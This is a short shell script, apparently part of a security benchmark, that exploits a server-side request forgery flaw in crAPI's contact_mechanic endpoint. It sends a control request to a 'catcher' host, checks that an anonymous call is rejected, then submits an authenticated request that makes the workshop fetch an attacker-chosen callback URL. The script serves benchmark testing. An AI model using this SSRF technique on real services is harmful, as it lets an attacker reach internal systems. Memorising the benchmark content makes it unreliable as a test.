#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# SSRF: contact_mechanic makes the workshop fetch a URL; the callback must come from the workshop, not here.
set -eu
B=${BASE:-http://crapi-web}
# Negative control: a direct request from this attacker container carries the control token.
curl -sS --max-time 10 -o /dev/null "http://catcher:9001/ctl/$CONTROL_TOKEN" || true
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' -X POST "$B/workshop/api/merchant/contact_mechanic" -H 'Content-Type: application/json' -d '{"mechanic_api":"http://127.0.0.1:1/"}')
[ "$CODE" = 401 ] || { echo "CONTROL_FAILED anon=$CODE"; exit 2; }
echo 'CONTROL_OK'
curl -sS --max-time 10 -X POST "$B/workshop/api/merchant/contact_mechanic" -H "Authorization: Bearer $USER_B_TOKEN" -H 'Content-Type: application/json' -d "{\"mechanic_api\":\"$API_005_URL\"}" >/dev/null
sleep 2
echo 'CALLBACK_SENT'